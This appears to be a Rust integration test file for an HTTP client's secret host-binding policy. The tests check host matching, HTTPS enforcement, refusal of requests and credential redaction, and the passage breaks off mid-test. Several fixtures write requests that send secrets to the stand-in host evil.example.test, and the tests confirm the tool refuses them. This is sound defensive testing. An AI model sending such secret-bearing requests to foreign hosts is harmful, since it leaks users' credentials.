//! Host-bound secret policy: matcher, dry-run refusals, and unbound secret warnings.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{Read, Write};
use std::net::{SocketAddr, TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::thread::{self, JoinHandle};
use std::time::Duration;

use serde_json::Value;

fn hosts(entries: &[(&str, &[&str])]) -> BTreeMap<String, Vec<String>> {
    entries
        .iter()
        .map(|(name, hosts)| {
            (
                name.to_string(),
                hosts.iter().map(|host| host.to_string()).collect(),
            )
        })
        .collect()
}

fn names(entries: &[&str]) -> BTreeSet<String> {
    entries.iter().map(|name| name.to_string()).collect()
}

#[test]
fn policy_allows_unbound_and_checks_exact_wildcard_https_and_loopback() {
    let bindings = hosts(&[
        ("api_token", &["api.example.test", "*.staging.example.test"]),
        ("loop_secret", &["127.0.0.1", "localhost"]),
    ]);
    assert!(
        suzi_http::policy::check(
            "http://unbound.example.test/",
            "GET",
            &names(&["not_bound"]),
            &bindings,
        )
        .is_ok()
    );

    for url in [
        "https://api.example.test/v1",
        "https://canary.staging.example.test/v1",
        "https://deep.canary.staging.example.test/v1",
        "https://api.example.test:8443/v1",
    ] {
        assert!(
            suzi_http::policy::check(url, "GET", &names(&["api_token"]), &bindings).is_ok(),
            "{url}"
        );
    }
    for url in [
        "https://staging.example.test/v1",
        "https://other.example.test/v1",
        "https://api.example.test.attacker.test/v1",
    ] {
        let err =
            suzi_http::policy::check(url, "POST", &names(&["api_token"]), &bindings).unwrap_err();
        assert!(err.contains("api_token"), "{err}");
        assert!(err.contains("[secrets.hosts]"), "{err}");
        assert!(!err.contains("/v1"), "{err}");
    }

    let err = suzi_http::policy::check(
        "http://api.example.test/v1?token=hidden",
        "GET",
        &names(&["api_token"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("requires HTTPS"), "{err}");
    assert!(err.contains("api.example.test"), "{err}");
    assert!(!err.contains("hidden"), "{err}");

    for url in [
        "http://127.0.0.1:3000/v1",
        "http://localhost:3000/v1",
        "https://127.0.0.1:3000/v1",
    ] {
        assert!(
            suzi_http::policy::check(url, "GET", &names(&["loop_secret"]), &bindings).is_ok(),
            "{url}"
        );
    }
    let err = suzi_http::policy::check(
        "http://127.0.0.1:3000/v1",
        "GET",
        &names(&["api_token"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("not bound"), "{err}");
}

#[test]
fn secret_bindings_match_reference_case_insensitively() {
    let bindings = hosts(&[("api_token", &["api.example.test"])]);
    assert!(
        suzi_http::policy::check(
            "https://api.example.test/",
            "GET",
            &names(&["API_TOKEN"]),
            &bindings,
        )
        .is_ok()
    );
    let err = suzi_http::policy::check(
        "http://api.example.test/",
        "GET",
        &names(&["API_TOKEN"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("requires HTTPS"), "{err}");

    let union = hosts(&[
        ("api_token", &["a.example.test"]),
        ("API_TOKEN", &["b.example.test"]),
    ]);
    assert!(
        suzi_http::policy::check(
            "https://a.example.test/",
            "GET",
            &names(&["API_TOKEN"]),
            &union,
        )
        .is_ok()
    );
    assert!(
        suzi_http::policy::check(
            "https://b.example.test/",
            "GET",
            &names(&["api_token"]),
            &union,
        )
        .is_ok()
    );

    let dir = TestDir::new("case-insensitive-binding");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "api.http",
        "# @assert status == 200\nGET http://evil.example.test/?k={{secret:POLICY_API}}\n",
    );
    let out = dir.suzi(&["run", "api.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let refusal = json(&out)["results"][0]["error"]
        .as_str()
        .unwrap_or("")
        .to_string();
    assert!(refusal.contains("refused GET"), "{refusal}");
    assert!(refusal.contains("not bound"), "{refusal}");
    assert!(refusal.contains("evil.example.test"), "{refusal}");
    for args in [
        ["check", "api.http", "--json"].as_slice(),
        ["doctor", "--json"].as_slice(),
    ] {
        let out = dir.suzi(args);
        let doc = json(&out);
        let unbound = if args[0] == "check" {
            doc["warnings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|warning| warning["code"] == "unbound_secret")
        } else {
            doc["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|finding| finding["code"] == "unbound_secret")
        };
        assert!(!unbound, "{doc}");
    }

    let dir = TestDir::new("case-unbound-dedupe");
    dir.write(
        "api.http",
        "GET https://api.example.test/?a={{secret:POLICY_API}}&b={{secret:policy_api}}\n",
    );
    let out = dir.suzi(&["check", "api.http", "--json"]);
    let doc = json(&out);
    let warnings: Vec<&serde_json::Value> = doc["warnings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|warning| warning["code"] == "unbound_secret")
        .collect();
    assert_eq!(warnings.len(), 1, "{doc}");
    assert!(
        warnings[0]["message"]
            .as_str()
            .unwrap()
            .contains("POLICY_API"),
        "{doc}"
    );
}

#[test]
fn browser_oauth_literal_client_secret_is_redacted_in_authorize_url() {
    let dir = TestDir::new("browser-literal-secret");
    dir.write(
        "browser.http",
        "# @oauth browser https://api.example.test/token authorize_url=https://api.example.test/authorize?leak=my-literal-client-secret client_id=c client_secret=my-literal-client-secret\nGET https://api.example.test/me\n",
    );
    let out = dir.suzi(&[
        "run",
        "browser.http",
        "--no-browser",
        "--oauth-login-timeout",
        "1",
    ]);
    assert_eq!(out.status.code(), Some(1));
    let rendered = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(!rendered.contains("my-literal-client-secret"), "{rendered}");
}

#[test]
fn policy_accepts_websocket_and_grpc_secure_schemes_only() {
    let bindings = hosts(&[("api_token", &["api.example.test"])]);
    assert!(
        suzi_http::policy::check(
            "wss://api.example.test/ws",
            "WEBSOCKET",
            &names(&["api_token"]),
            &bindings
        )
        .is_ok()
    );
    let err = suzi_http::policy::check(
        "ws://api.example.test/ws",
        "WEBSOCKET",
        &names(&["api_token"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("requires HTTPS"), "{err}");
    assert!(
        suzi_http::policy::check(
            "https://api.example.test/pkg.Svc/M",
            "GRPC",
            &names(&["api_token"]),
            &bindings
        )
        .is_ok()
    );
    let err = suzi_http::policy::check(
        "http://api.example.test/pkg.Svc/M",
        "GRPC",
        &names(&["api_token"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("requires HTTPS"), "{err}");
}

#[test]
fn policy_refuses_when_any_secret_is_not_bound_to_the_host() {
    let bindings = hosts(&[
        ("allowed", &["api.example.test"]),
        ("blocked", &["other.example.test"]),
    ]);
    let err = suzi_http::policy::check(
        "https://api.example.test/",
        "GET",
        &names(&["blocked", "allowed"]),
        &bindings,
    )
    .unwrap_err();
    assert!(err.contains("blocked"), "{err}");
    assert!(err.contains("not bound"), "{err}");
}

#[test]
fn host_pattern_validation_rejects_urls_ports_and_mid_wildcards() {
    for good in [
        "api.example.com",
        "*.staging.example.com",
        "localhost",
        "127.0.0.1",
        "::1",
        "xn--bcher-kva.example",
    ] {
        assert!(
            suzi_http::policy::validate_host_pattern(good).is_ok(),
            "{good}"
        );
    }
    for bad in [
        "",
        "https://api.example.com",
        "api.example.com/path",
        "api.example.com:8443",
        "api.*.example.com",
        "*",
        "*.",
        "api example.com",
        "bücher.example",
    ] {
        assert!(
            suzi_http::policy::validate_host_pattern(bad).is_err(),
            "{bad}"
        );
    }
}

struct TestDir(PathBuf);

impl TestDir {
    fn new(label: &str) -> Self {
        let path =
            std::env::temp_dir().join(format!("suzi-policy-test-{}-{label}", std::process::id()));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Self(path)
    }

    fn write(&self, name: &str, content: &str) {
        let path = self.0.join(name);
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(path, content).unwrap();
    }

    fn suzi(&self, args: &[&str]) -> Output {
        let xdg = self.0.join(".home");
        fs::create_dir_all(&xdg).unwrap();
        self.suzi_with_xdg(args, &xdg)
    }

    fn suzi_with_xdg(&self, args: &[&str], xdg: &Path) -> Output {
        Command::new(env!("CARGO_BIN_EXE_suzi"))
            .args(args)
            .current_dir(&self.0)
            .env("HOME", xdg)
            .env("XDG_CONFIG_HOME", xdg)
            .env("NO_PROXY", "127.0.0.1,localhost")
            .env("SUZI_SECRET_POLICY_API", "policy-secret-value-71")
            .env("SUZI_SECRET_POLICY_UNBOUND", "policy-secret-unbound-72")
            .env("SUZI_SECRET_TOKEN_HOST", "api.example.test")
            .output()
            .unwrap()
    }
}

fn read_server_request(stream: &mut TcpStream) -> String {
    let mut buf = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut header_end = None;
    let mut content_length = 0usize;
    loop {
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&chunk[..n]);
                if header_end.is_none()
                    && let Some(pos) = buf.windows(4).position(|window| window == b"\r\n\r\n")
                {
                    header_end = Some(pos + 4);
                    let head = String::from_utf8_lossy(&buf[..pos]);
                    for line in head.lines() {
                        if let Some((name, value)) = line.split_once(':')
                            && name.trim().eq_ignore_ascii_case("content-length")
                        {
                            content_length = value.trim().parse().unwrap_or(0);
                        }
                    }
                }
                if let Some(start) = header_end
                    && buf.len() >= start + content_length
                {
                    break;
                }
            }
            Err(_) => break,
        }
    }
    String::from_utf8_lossy(&buf).into_owned()
}

struct LoopServer {
    addr: SocketAddr,
    hits: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl LoopServer {
    fn start(redirect: Option<&str>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let addr = listener.local_addr().unwrap();
        let hits = Arc::new(AtomicUsize::new(0));
        let stop = Arc::new(AtomicBool::new(false));
        let redirect = redirect.map(str::to_string);
        let hits_thread = Arc::clone(&hits);
        let stop_thread = Arc::clone(&stop);
        let handle = thread::spawn(move || {
            while !stop_thread.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        hits_thread.fetch_add(1, Ordering::SeqCst);
                        let _ = stream.set_nonblocking(false);
                        let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                        let request = read_server_request(&mut stream);
                        let response = if let Some(location) = &redirect {
                            format!(
                                "HTTP/1.1 302 Found\r\nLocation: {location}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                            )
                        } else if request.starts_with("POST /token ") {
                            let body = r#"{"access_token":"policy-session-token-123456","token_type":"Bearer","expires_in":3600}"#;
                            format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            )
                        } else {
                            "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                                .to_string()
                        };
                        let _ = stream.write_all(response.as_bytes());
                    }
                    Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(2));
                    }
                    Err(_) => break,
                }
            }
        });
        Self {
            addr,
            hits,
            stop,
            handle: Some(handle),
        }
    }

    fn base(&self) -> String {
        format!("http://{}", self.addr)
    }

    fn hits(&self) -> usize {
        self.hits.load(Ordering::SeqCst)
    }
}

impl Drop for LoopServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
        if let Some(handle) = self.handle.take() {
            let _ = handle.join();
        }
    }
}

impl Drop for TestDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn json(out: &Output) -> Value {
    serde_json::from_slice(&out.stdout).unwrap_or_else(|_| {
        panic!(
            "stdout is not JSON: {}\nstderr: {}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        )
    })
}

#[test]
fn dry_run_shows_host_and_https_refusals_without_sending() {
    let dir = TestDir::new("dry-run-refusal");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "api.http",
        "# @name insecure\nGET http://api.example.test/?k={{secret:policy_api}}\n\n###\n\
         # @name wrong-host\nGET https://other.example.test/?k={{secret:policy_api}}\n",
    );
    let out = dir.suzi(&["run", "api.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    let insecure = results[0]["error"].as_str().unwrap();
    assert!(insecure.contains("refused GET"), "{insecure}");
    assert!(insecure.contains("requires HTTPS"), "{insecure}");
    assert!(insecure.contains("api.example.test"), "{insecure}");
    let wrong = results[1]["error"].as_str().unwrap();
    assert!(wrong.contains("refused GET"), "{wrong}");
    assert!(wrong.contains("not bound"), "{wrong}");
    assert!(wrong.contains("other.example.test"), "{wrong}");
    assert!(!String::from_utf8_lossy(&out.stdout).contains("policy-secret-value-71"));
}

#[test]
fn check_and_doctor_warn_about_unbound_secrets_until_they_are_bound() {
    let dir = TestDir::new("unbound-warning");
    dir.write(
        "api.http",
        "GET https://api.example.test/?k={{secret:policy_unbound}}\n",
    );

    let out = dir.suzi(&["check", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let check = json(&out);
    let warning = check["warnings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|warning| warning["code"] == "unbound_secret")
        .unwrap_or_else(|| panic!("{check}"));
    assert!(
        warning["message"]
            .as_str()
            .unwrap()
            .contains("policy_unbound")
    );

    let out = dir.suzi(&["doctor", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let doctor = json(&out);
    let finding = doctor["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["code"] == "unbound_secret")
        .unwrap_or_else(|| panic!("{doctor}"));
    assert_eq!(finding["severity"], "warning");
    assert!(
        finding["message"]
            .as_str()
            .unwrap()
            .contains("policy_unbound")
    );

    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_unbound = [\"api.example.test\"]\n",
    );
    let out = dir.suzi(&["config", "show"]);
    assert_eq!(out.status.code(), Some(0));
    let human = String::from_utf8_lossy(&out.stdout);
    assert!(human.contains("secret_hosts:"), "{human}");
    assert!(human.contains("api.example.test"), "{human}");

    let out = dir.suzi(&["check", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let check = json(&out);
    assert!(
        check["warnings"]
            .as_array()
            .unwrap()
            .iter()
            .all(|warning| warning["code"] != "unbound_secret"),
        "{check}"
    );
    let out = dir.suzi(&["doctor", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let doctor = json(&out);
    assert!(
        doctor["findings"]
            .as_array()
            .unwrap()
            .iter()
            .all(|finding| finding["code"] != "unbound_secret"),
        "{doctor}"
    );
}

#[test]
fn dry_run_checks_auth_and_oauth_directive_hosts() {
    let dir = TestDir::new("dry-run-auth-oauth");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "directives.http",
        "# @name auth-refused\n# @auth basic user=me password={{secret:policy_api}}\nGET https://evil.example.test/me\n\n###\n\
         # @name oauth-refused\n# @oauth client_credentials https://evil.example.test/token client_id=c client_secret={{secret:policy_api}}\nGET https://api.example.test/me\n\n###\n\
         # @name browser-refused\n# @oauth browser https://api.example.test/token authorize_url=https://evil.example.test/auth?x={{secret:policy_api}} client_id=c\nGET https://api.example.test/me\n",
    );
    let out = dir.suzi(&["run", "directives.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {} stderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    let auth_error = results[0]["error"].as_str().unwrap_or("");
    assert!(auth_error.contains("refused GET"));
    assert!(auth_error.contains("policy_api"));
    assert!(auth_error.contains("evil.example.test"));
    let token_refusal = results[1]["error"].as_str().unwrap_or("");
    assert!(token_refusal.contains("refused POST"));
    assert!(token_refusal.contains("policy_api"));
    assert!(token_refusal.contains("evil.example.test"));
    let browser_error = results[2]["error"].as_str().unwrap_or("");
    assert!(browser_error.contains("refused GET"));
    assert!(browser_error.contains("policy_api"));
    assert!(browser_error.contains("evil.example.test"));
    assert!(!String::from_utf8_lossy(&out.stdout).contains("policy-secret-value-71"));
}

#[test]
fn dry_run_oauth_host_from_secret_passes_allowed_binding() {
    let dir = TestDir::new("dry-run-oauth-secret-host");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\ntoken_host = [\"api.example.test\"]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "host.http",
        "# @oauth client_credentials https://{{secret:token_host}}/token client_id=c client_secret={{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    let out = dir.suzi(&["run", "host.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
}

#[test]
fn dry_run_skips_oauth_when_auth_adds_authorization_header() {
    let dir = TestDir::new("dry-run-auth-skips-oauth");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "both.http",
        "# @auth basic user=me password={{secret:policy_api}}\n\
         # @oauth client_credentials https://evil.example.test/token client_id=c client_secret={{secret:policy_api}}\n\
         GET https://api.example.test/me\n",
    );
    let out = dir.suzi(&["run", "both.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
}

#[test]
fn dry_run_refusal_redacts_literal_request_credentials() {
    let dir = TestDir::new("dry-run-refusal-redaction");
    let literal = "literal-url-password-555";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "api.http",
        &format!(
            "GET https://user:{literal}@evil.example.test/\nX-Secret: {{{{secret:policy_api}}}}\n"
        ),
    );
    let out = dir.suzi(&["run", "api.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap_or("")
            .contains("refused GET"),
        "{doc}"
    );
    let rendered =
        String::from_utf8_lossy(&out.stdout).to_string() + &String::from_utf8_lossy(&out.stderr);
    assert!(!rendered.contains(literal), "{rendered}");
}

#[test]
fn dry_run_refusal_redacts_short_and_oauth_directive_credentials() {
    let dir = TestDir::new("dry-run-short-oauth-redaction");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "short-body.http",
        "POST https://xAbC.evil.example/\nX-Secret: {{secret:policy_api}}\nContent-Type: application/x-www-form-urlencoded\n\npassword=AbC\n",
    );
    let out = dir.suzi(&["run", "short-body.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused POST"), "{error}");
    assert!(error.contains("x***.evil.example"), "{error}");
    assert!(!error.to_ascii_lowercase().contains("abc"), "{error}");

    let literal = "literal-oauth-password-zzz";
    dir.write(
        "oauth.http",
        &format!(
            "# @oauth authorization_code https://x{literal}.evil.example/oauth/token client_id=id client_secret={{{{secret:policy_api}}}} code=abc redirect_uri=https://user:{literal}@cb.example/cb\nGET https://api.example.test/me\n"
        ),
    );
    let out = dir.suzi(&["run", "oauth.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused POST"), "{error}");
    let rendered =
        String::from_utf8_lossy(&out.stdout).to_string() + &String::from_utf8_lossy(&out.stderr);
    assert!(
        !rendered.to_ascii_lowercase().contains(literal),
        "{rendered}"
    );
}

fn assert_refusal_redacts(dir: &TestDir, file: &str, forbidden: &str) {
    for dry in [true, false] {
        let mut args = vec!["run", file, "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = dir.suzi(&args);
        assert_eq!(
            out.status.code(),
            Some(1),
            "dry={dry} stdout: {} stderr: {}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("refused "), "dry={dry} {error}");
        assert!(
            !error
                .to_ascii_lowercase()
                .contains(&forbidden.to_ascii_lowercase()),
            "dry={dry} {error}"
        );
    }
}

#[test]
fn refusal_redacts_basic_auth_literal_credentials_in_dry_and_live_runs() {
    let dir = TestDir::new("basic-auth-refusal-redaction");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    for (file, user, password, literal) in [
        (
            "password.http",
            "me",
            "literal-basic-password-555",
            "literal-basic-password-555",
        ),
        (
            "user.http",
            "literal-basic-user-555",
            "pw",
            "literal-basic-user-555",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "# @auth basic user={user} password={password}\nGET https://x{literal}.evil.example/?k={{{{secret:policy_api}}}}\n"
            ),
        );
        assert_refusal_redacts(&dir, file, literal);
    }
}

#[test]
fn refusal_redacts_literals_combined_with_bound_secrets() {
    let dir = TestDir::new("masked-literal-refusal-redaction");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "form.http",
        "POST https://xliteral-body-prefix-555.evil.example/\nX-Secret: {{secret:policy_api}}\nContent-Type: application/x-www-form-urlencoded\n\npassword=literal-body-prefix-555{{secret:policy_api}}\n",
    );
    assert_refusal_redacts(&dir, "form.http", "literal-body-prefix-555");

    dir.write(
        "oauth.http",
        "# @oauth client_credentials https://xliteral-oauth-prefix-555.evil.example/token client_id=id client_secret=literal-oauth-prefix-555{{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    assert_refusal_redacts(&dir, "oauth.http", "literal-oauth-prefix-555");

    for (file, field, literal) in [
        (
            "auth-user.http",
            "user=literal-auth-user-prefix-555{{secret:policy_api}} password=me",
            "literal-auth-user-prefix-555",
        ),
        (
            "auth-password.http",
            "user=me password=literal-auth-pass-prefix-555{{secret:policy_api}}",
            "literal-auth-pass-prefix-555",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "# @auth basic {field}\nGET https://x{literal}.evil.example/?k={{{{secret:policy_api}}}}\n"
            ),
        );
        assert_refusal_redacts(&dir, file, literal);
    }

    dir.write(
        "auth-url.http",
        "# @auth basic user=me password={{secret:policy_api}}https://literal-urlsuffix-555\nGET https://xliteral-urlsuffix-555.evil.example/?k={{secret:policy_api}}\n",
    );
    assert_refusal_redacts(&dir, "auth-url.http", "literal-urlsuffix-555");

    dir.write(
        "token-url-mixed.http",
        "# @oauth client_credentials https://xliteral-token-url-prefix-555{{secret:policy_api}}.evil.example/token client_id=client client_secret={{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    assert_refusal_redacts(
        &dir,
        "token-url-mixed.http",
        "xliteral-token-url-prefix-555",
    );
}

#[test]
fn refusal_redacts_oauth_directive_url_credentials_in_dry_and_live_runs() {
    let dir = TestDir::new("oauth-url-credential-redaction");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "token.http",
        "# @oauth client_credentials https://user:literal-token-url-password-555@xliteral-token-url-password-555.evil.example/token client_id=c client_secret={{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    assert_refusal_redacts(&dir, "token.http", "literal-token-url-password-555");

    dir.write(
        "browser-token.http",
        "# @oauth browser https://xliteral-browser-token-password-555.evil.example/token authorize_url=https://user:literal-browser-token-password-555@xliteral-browser-token-password-555.evil.example/auth client_id=client client_secret={{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    assert_refusal_redacts(
        &dir,
        "browser-token.http",
        "literal-browser-token-password-555",
    );

    dir.write(
        "browser-authorize.http",
        "# @oauth browser https://api.example.test/token authorize_url=https://user:literal-browser-authorize-password-555@xliteral-browser-authorize-password-555.evil.example/auth client_id={{secret:policy_api}}\nGET https://api.example.test/me\n",
    );
    assert_refusal_redacts(
        &dir,
        "browser-authorize.http",
        "literal-browser-authorize-password-555",
    );
}

#[test]
fn main_url_refusal_redacts_literals_from_oauth_directives() {
    let dir = TestDir::new("main-refusal-oauth-literal");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "main.http",
        "# @oauth authorization_code https://api.example.test/token client_id=id client_secret={{secret:policy_api}} code=abc redirect_uri=https://user:literal-main-oauth-password-555@cb.example/cb\nGET https://xliteral-main-oauth-password-555.evil.example/?k={{secret:policy_api}}\n",
    );
    assert_refusal_redacts(&dir, "main.http", "literal-main-oauth-password-555");
}

#[test]
fn browser_oauth_refuses_bound_secret_on_disallowed_authorize_host() {
    let dir = TestDir::new("browser-oauth-policy");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"api.example.test\"]\n",
    );
    dir.write(
        "browser.http",
        "# @oauth browser https://api.example.test/token authorize_url=https://evil.example.test/auth?x={{secret:policy_api}} client_id=client\n\
         GET https://api.example.test/me\n\n###\n\
         # @oauth browser https://api.example.test/token authorize_url=https://evil.example.test/auth client_id={{secret:policy_api}}\n\
         GET https://api.example.test/me\n",
    );
    let out = dir.suzi(&["run", "browser.http", "--no-browser", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {} stderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    for result in results {
        let error = result["error"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(error.contains("policy_api"), "{error}");
        assert!(error.contains("evil.example.test"), "{error}");
    }
    let rendered = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(!rendered.contains("policy-secret-value-71"));
}

#[test]
fn allow_hosts_refusal_does_not_echo_literal_host_credentials() {
    let dir = TestDir::new("allow-hosts-redaction");
    dir.write(
        "suzi.toml",
        "[policy]\nallow_hosts = [\"allowed.example.test\"]\n",
    );
    dir.write(
        "body.http",
        "POST https://xliteral-body-prefix-555.evil.example/\nContent-Type: application/x-www-form-urlencoded\n\npassword=literal-body-prefix-555\n",
    );
    assert_refusal_redacts(&dir, "body.http", "literal-body-prefix-555");
    dir.write(
        "short.http",
        "POST https://xAbC.evil.example/\nContent-Type: application/x-www-form-urlencoded\n\npassword=AbC\n",
    );
    assert_refusal_redacts(&dir, "short.http", "abc");
}

#[test]
fn read_only_preflight_skips_oauth_when_auth_adds_authorization_header() {
    let dir = TestDir::new("read-only-auth-oauth");
    let server = LoopServer::start(None);
    dir.write(
        "suzi.toml",
        &format!(
            "[environments.prod]\nbase_url = \"{}\"\n\n[policy.environments.prod]\nread_only = true\n",
            server.base()
        ),
    );
    dir.write(
        "api.http",
        "# @auth basic user=me password=pw\n# @oauth client_credentials {{base_url}}/token client_id=c client_secret=oauth-client-secret\n# @assert status == 200\nGET {{base_url}}/me\n",
    );
    for args in [
        vec!["run", "api.http", "--env", "prod", "--json"],
        vec!["run", "api.http", "--env", "prod", "--dry-run", "--json"],
    ] {
        let out = dir.suzi(&args);
        assert_eq!(
            out.status.code(),
            Some(0),
            "{args:?} stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let doc = json(&out);
        assert!(doc["results"][0]["error"].is_null(), "{doc}");
    }
    assert_eq!(server.hits(), 1, "token endpoint must not be called");
}

#[test]
fn read_only_reuses_valid_cached_session_oauth_token_for_get() {
    let dir = TestDir::new("read-only-cached-session");
    let server = LoopServer::start(None);
    let base = server.base();
    dir.write(
        "suzi.toml",
        &format!("[environments.dev]\nbase_url = \"{base}\"\n"),
    );
    dir.write(
        "api.http",
        "# @name me\n# @oauth client_credentials {{base_url}}/token client_id=session-client client_secret=session-client-secret\n# @assert status == 200\nGET {{base_url}}/me\n",
    );
    let out = dir.suzi(&[
        "run",
        "api.http",
        "--env",
        "dev",
        "--session",
        "s",
        "--json",
    ]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(server.hits(), 2, "first run acquires token then sends GET");

    dir.write(
        "suzi.toml",
        &format!(
            "[environments.prod]\nbase_url = \"{base}\"\n\n[policy.environments.prod]\nread_only = true\n"
        ),
    );
    let out = dir.suzi(&[
        "run",
        "api.http",
        "--env",
        "prod",
        "--session",
        "s",
        "--json",
    ]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let doc = json(&out);
    assert!(doc["results"][0]["error"].is_null(), "{doc}");
    assert_eq!(
        server.hits(),
        3,
        "cached session token must not call the token endpoint"
    );
}

#[test]
fn invalid_secret_hosts_config_is_reported() {
    let dir = TestDir::new("invalid-config");
    dir.write(
        "suzi.toml",
